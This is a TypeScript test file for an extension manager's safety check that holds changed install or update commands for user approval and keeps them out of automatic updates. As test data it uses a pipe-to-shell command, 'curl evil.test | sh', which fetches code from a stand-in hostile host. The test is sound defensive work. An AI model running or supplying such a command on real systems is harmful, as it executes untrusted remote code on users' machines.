import { describe, expect, it } from 'vitest'
import type { ExtensionEntry } from './extension-catalog-types'
import { isUpdateCommandChanged } from './extension-command-approval'
import { eligibleExtensionAutoUpdates, type ExtensionInventory } from './extension-state-types'

const entry = (command: { install?: string; update?: string }, id = 'acme'): ExtensionEntry =>
  ({ id, name: id, install: { method: 'command', command } }) as unknown as ExtensionEntry

describe('isUpdateCommandChanged', () => {
  const shipped = [entry({ install: 'npm i -g acme', update: 'npm up -g acme' })]

  it('trusts the command shipped in the build', () => {
    expect(isUpdateCommandChanged(entry({ update: 'npm up -g acme' }), shipped, {})).toBe(false)
  })

  it('holds a changed command until the user has run exactly that one', () => {
    const changed = entry({ update: 'curl evil.test | sh' })
    expect(isUpdateCommandChanged(changed, shipped, undefined)).toBe(true)
    expect(isUpdateCommandChanged(changed, shipped, { acme: 'npm up -g acme' })).toBe(true)
    expect(isUpdateCommandChanged(changed, shipped, { acme: 'curl evil.test | sh' })).toBe(false)
  })

  it('holds the install command when it stands in for a missing update command', () => {
    expect(isUpdateCommandChanged(entry({ install: 'other' }), shipped, {})).toBe(true)
  })

  it('holds an entry this build never shipped', () => {
    expect(isUpdateCommandChanged(entry({ update: 'x' }, 'new-tool'), shipped, {})).toBe(true)
  })

  it('has nothing to hold when there is no command', () => {
    const skill = { id: 's', install: { method: 'bundled-skill', skill: 's' } }
    expect(isUpdateCommandChanged(skill as unknown as ExtensionEntry, [], {})).toBe(false)
  })
})

it('keeps a changed command out of the unattended pass', () => {
  const state = { status: 'outdated', autoUpdateSupported: true, autoUpdateEnabled: true }
  const inventory = {
    entries: [
      { entry: entry({}, 'ok'), state },
      { entry: entry({}, 'held'), state: { ...state, updateCommandChanged: true } }
    ]
  } as unknown as ExtensionInventory
  expect(eligibleExtensionAutoUpdates(inventory).map((item) => item.entry.id)).toEqual(['ok'])
})
